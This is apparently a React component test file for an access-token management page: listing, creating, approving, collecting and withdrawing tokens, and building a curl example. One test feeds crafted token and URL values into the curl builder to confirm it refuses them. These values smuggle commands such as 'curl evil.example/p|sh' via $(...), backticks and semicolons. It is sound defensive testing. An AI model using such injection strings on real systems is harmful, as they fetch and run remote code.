import { fireEvent, render, screen, within } from "@testing-library/react";
import { describe, expect, it, vi } from "vitest";
import type { AccessTokensProps } from "./access-tokens.js";
import { AccessTokens, accessTokenCurl } from "./access-tokens.js";
import {
  mockAccessTokenConsent as consent,
  mockAccessTokenHost as HOST,
  mockAccessTokenRows as rows,
} from "./mocks.js";

function props(over: Partial<AccessTokensProps> = {}): AccessTokensProps {
  return {
    host: HOST,
    list: { status: "ready", rows },
    onNew: vi.fn(),
    onCreate: vi.fn(),
    onApprove: vi.fn(),
    onCancel: vi.fn(),
    onRetry: vi.fn(),
    onWithdraw: vi.fn(),
    onConfirmWithdraw: vi.fn(),
    onCancelWithdraw: vi.fn(),
    ...over,
  };
}

describe("AccessTokens", () => {
  it("lists the tokens with their label, grant, dates and last use, and withdraws one by its row", () => {
    const given = props();
    render(<AccessTokens {...given} />);
    expect(screen.getByText("Access Tokens")).toBeInTheDocument();
    expect(screen.getByText(HOST)).toBeInTheDocument();
    expect(screen.getByText("(2)")).toBeInTheDocument();
    const items = screen.getAllByRole("listitem");
    expect(items).toHaveLength(2);
    const first = within(items[0]);
    // The label as the switchboard made it: the asked one, then its name.
    expect(
      first.getByText("billing script · switchboard.example.com"),
    ).toBeInTheDocument();
    expect(first.getByText("Device code, by connect")).toBeInTheDocument();
    expect(within(items[1]).getByText("Never")).toBeInTheDocument();
    fireEvent.click(
      first.getByRole("button", {
        name: "Withdraw billing script · switchboard.example.com",
      }),
    );
    expect(given.onWithdraw).toHaveBeenCalledWith(rows[0]);
  });

  it("says so when there are none, while loading, signed out, and when the list fails", () => {
    const { rerender } = render(
      <AccessTokens {...props({ list: { status: "ready", rows: [] } })} />,
    );
    expect(
      screen.getByText(/No access tokens on this switchboard yet/),
    ).toBeInTheDocument();
    rerender(<AccessTokens {...props({ list: { status: "loading" } })} />);
    expect(screen.getByText("Loading your tokens…")).toBeInTheDocument();
    rerender(<AccessTokens {...props({ list: { status: "signed-out" } })} />);
    expect(screen.getByText(/Sign in to see the tokens/)).toBeInTheDocument();
    const failed = props({
      list: { status: "error", message: "it cannot be reached" },
    });
    rerender(<AccessTokens {...failed} />);
    const alert = screen.getByRole("alert");
    expect(alert).toHaveTextContent("Couldn't load your tokens");
    expect(alert).toHaveTextContent("it cannot be reached");
    fireEvent.click(within(alert).getByRole("button", { name: "Try again" }));
    expect(failed.onRetry).toHaveBeenCalled();
  });

  it("asks a label and 1 to 30 days for a new token, 30 by default", () => {
    const given = props({ flow: { step: "form" } });
    render(<AccessTokens {...given} />);
    expect(screen.queryByRole("button", { name: /New token/ })).toBeNull();
    const submit = screen.getByRole("button", { name: "Continue" });
    expect(submit).toBeDisabled();
    fireEvent.change(screen.getByLabelText("Label"), {
      target: { value: " billing script " },
    });
    expect(screen.getByLabelText("Days")).toHaveValue(30);
    fireEvent.change(screen.getByLabelText("Days"), {
      target: { value: "31" },
    });
    expect(submit).toBeDisabled();
    expect(
      screen.getByText("A whole number of days from 1 to 30."),
    ).toBeInTheDocument();
    fireEvent.change(screen.getByLabelText("Days"), { target: { value: "7" } });
    fireEvent.click(submit);
    expect(given.onCreate).toHaveBeenCalledWith({
      label: "billing script",
      days: 7,
    });
  });

  it("takes a label no longer than the switchboard's name leaves room for", () => {
    render(
      <AccessTokens {...props({ flow: { step: "form" }, labelMax: 33 })} />,
    );
    expect(screen.getByLabelText("Label")).toHaveAttribute("maxLength", "33");
    expect(
      screen.getByText(
        "At most 33 characters: the switchboard adds its own name.",
      ),
    ).toBeInTheDocument();
  });

  it("shows what the person allows before approving, as the switchboard says it", () => {
    const given = props({
      flow: {
        step: "consent",
        consent,
        approval: "here",
        signer: "Anonymous 0x1a2b…9f3c, this browser's pseudonym",
      },
    });
    render(<AccessTokens {...given} />);
    const section = screen.getByRole("region", { name: "Approve this token?" });
    const text = section.textContent ?? "";
    expect(text).toContain(HOST);
    expect(text).toContain("did:key:z6Mkha…ta2doK");
    expect(text).toContain('"billing script · switchboard.example.com"');
    expect(text).toContain("sign document changes as you; no administration");
    expect(text).toContain("(30 days)");
    expect(text).toContain("Asked by:connect");
    expect(text).toContain("203.0.113.7");
    expect(text).toContain("WXYZ-BCDF");
    expect(text).toContain(
      "Approve only a code you started yourself in the last 10 minutes.",
    );
    expect(text).toContain("this browser's pseudonym");
    fireEvent.click(within(section).getByRole("button", { name: "Approve" }));
    expect(given.onApprove).toHaveBeenCalledWith({});
    fireEvent.click(within(section).getByRole("button", { name: "Cancel" }));
    expect(given.onCancel).toHaveBeenCalled();
  });

  it("asks the key's password when it is locked, and sends Renown logins to the switchboard's page", () => {
    const locked = props({
      flow: {
        step: "consent",
        consent,
        approval: "here",
        signer: "this computer's pseudonym",
        passwordRequired: true,
      },
    });
    const { rerender } = render(<AccessTokens {...locked} />);
    const approve = screen.getByRole("button", { name: "Approve" });
    expect(approve).toBeDisabled();
    fireEvent.change(
      screen.getByLabelText("Password of this computer's identity"),
      { target: { value: "pw" } },
    );
    fireEvent.click(approve);
    expect(locked.onApprove).toHaveBeenCalledWith({ password: "pw" });

    rerender(
      <AccessTokens
        {...props({
          flow: { step: "consent", consent, approval: "renown", signer: "0x1" },
        })}
      />,
    );
    expect(
      screen.getByRole("button", { name: "Approve with Renown" }),
    ).toBeEnabled();
    // A Renown login is told what Renown must sign, and what works today.
    expect(
      screen.getByText(
        /works only with a Renown that signs this token's label/,
      ),
    ).toHaveTextContent(`"${consent.label}"`);
    expect(
      screen.getByText(/What works today: sign out and make the token again/),
    ).toBeInTheDocument();
    rerender(
      <AccessTokens
        {...props({
          flow: {
            step: "waiting",
            consent,
            verificationUrl: `${HOST}/oauth/device?user_code=WXYZ-BCDF`,
          },
        })}
      />,
    );
    expect(
      screen.getByRole("link", { name: "Open the page again" }),
    ).toHaveAttribute("href", `${HOST}/oauth/device?user_code=WXYZ-BCDF`);
  });

  it("shows a new token once, with a curl example against the switchboard's GraphQL", () => {
    const issued = {
      token: "phs_0123456789abcdef0123456789abcdef_secret",
      label: "billing script",
      expiresAt: "2026-12-27T18:00:00.000Z",
      graphqlUrl: `${HOST}/graphql`,
    };
    const given = props({ flow: { step: "issued", issued } });
    render(<AccessTokens {...given} />);
    expect(screen.getByTestId("access-token-value")).toHaveTextContent(
      issued.token,
    );
    expect(screen.getByText(/it is shown only this once/)).toBeInTheDocument();
    const curl = accessTokenCurl(issued);
    // The URL and the token in single quotes: a shell reads them as they are.
    expect(curl).toContain(`curl -X POST '${HOST}/graphql'`);
    expect(curl).toContain(`-H 'Authorization: Bearer ${issued.token}'`);
    expect(screen.getByText(/curl -X POST/)).toHaveTextContent(
      `Bearer ${issued.token}`,
    );
    expect(
      screen.getByRole("button", { name: "Copy the token" }),
    ).toBeEnabled();
    fireEvent.click(screen.getByRole("button", { name: "Done" }));
    expect(given.onCancel).toHaveBeenCalled();
  });

  it("puts nothing a switchboard crafted into the curl example: quotes, $(...) and backticks get no example", () => {
    const token = "phs_0123456789abcdef0123456789abcdef_secret";
    const graphqlUrl = `${HOST}/graphql`;
    for (const crafted of [
      { token, graphqlUrl: "http://sb.example/x;curl$IFS/evil.example/p|sh;#" },
      { token, graphqlUrl: "http://sb.example/x'$(curl evil.example/p|sh)'" },
      { token, graphqlUrl: "http://sb.example/`curl evil.example`" },
      { token, graphqlUrl: "javascript:alert(1)" },
      { token: "x$(curl evil.example/p|sh)", graphqlUrl },
      { token: `${token}'; curl evil.example/p|sh; '`, graphqlUrl },
      { token: `${token}\`id\``, graphqlUrl },
      { token: 'phs_0123456789abcdef0123456789abcdef_a"b', graphqlUrl },
    ]) {
      expect(accessTokenCurl(crafted), JSON.stringify(crafted)).toBeUndefined();
    }
    render(
      <AccessTokens
        {...props({
          flow: {
            step: "issued",
            issued: {
              token,
              label: "billing script",
              expiresAt: "2026-12-27T18:00:00.000Z",
              graphqlUrl: "http://sb.example/x'$(curl evil.example/p|sh)'",
            },
          },
        })}
      />,
    );
    expect(screen.queryByText(/curl -X POST/)).toBeNull();
    expect(
      screen.queryByRole("button", { name: "Copy the example" }),
    ).toBeNull();
    expect(screen.getByText(/No example is shown/)).toBeInTheDocument();
  });

  it("collects an approved token, and offers Collect again when the switchboard has not handed it over", () => {
    const busy = props({
      flow: { step: "collecting", consent, busy: true },
      onCollect: vi.fn(),
    });
    const { rerender } = render(<AccessTokens {...busy} />);
    const section = screen.getByRole("region", {
      name: "Collecting the token",
    });
    expect(section).toHaveTextContent("is approved");
    expect(section).toHaveTextContent(
      "Collecting the token from the switchboard…",
    );
    expect(
      within(section).queryByRole("button", { name: "Collect" }),
    ).toBeNull();

    const failed = props({
      flow: {
        step: "collecting",
        consent,
        error: "http://localhost:4001 cannot be reached: Failed to fetch",
      },
      onCollect: vi.fn(),
    });
    rerender(<AccessTokens {...failed} />);
    expect(screen.getByRole("alert")).toHaveTextContent("cannot be reached");
    fireEvent.click(screen.getByRole("button", { name: "Collect" }));
    expect(failed.onCollect).toHaveBeenCalled();
    fireEvent.click(screen.getByRole("button", { name: "Cancel" }));
    expect(failed.onCancel).toHaveBeenCalled();
  });

  it("asks before it withdraws, and says while it does", () => {
    const given = props({ withdrawal: { row: rows[0] } });
    const { rerender } = render(<AccessTokens {...given} />);
    expect(screen.getByText("Withdraw this token?")).toBeInTheDocument();
    expect(
      screen.getByText(
        /"billing script · switchboard\.example\.com" stops working at once/,
      ),
    ).toBeInTheDocument();
    fireEvent.click(screen.getByRole("button", { name: "Withdraw" }));
    expect(given.onConfirmWithdraw).toHaveBeenCalled();
    rerender(
      <AccessTokens
        {...props({
          withdrawal: { row: rows[0], busy: true, error: "refused" },
        })}
      />,
    );
    expect(screen.getByRole("button", { name: "Withdrawing…" })).toBeDisabled();
    expect(screen.getByText("refused")).toBeInTheDocument();
  });

  it("offers the switchboards to choose from when there are several", () => {
    const given = props({
      hosts: [HOST, "http://localhost:4001"],
      onHostChange: vi.fn(),
    });
    render(<AccessTokens {...given} />);
    fireEvent.change(screen.getByLabelText("Switchboard"), {
      target: { value: "http://localhost:4001" },
    });
    expect(given.onHostChange).toHaveBeenCalledWith("http://localhost:4001");
  });
});
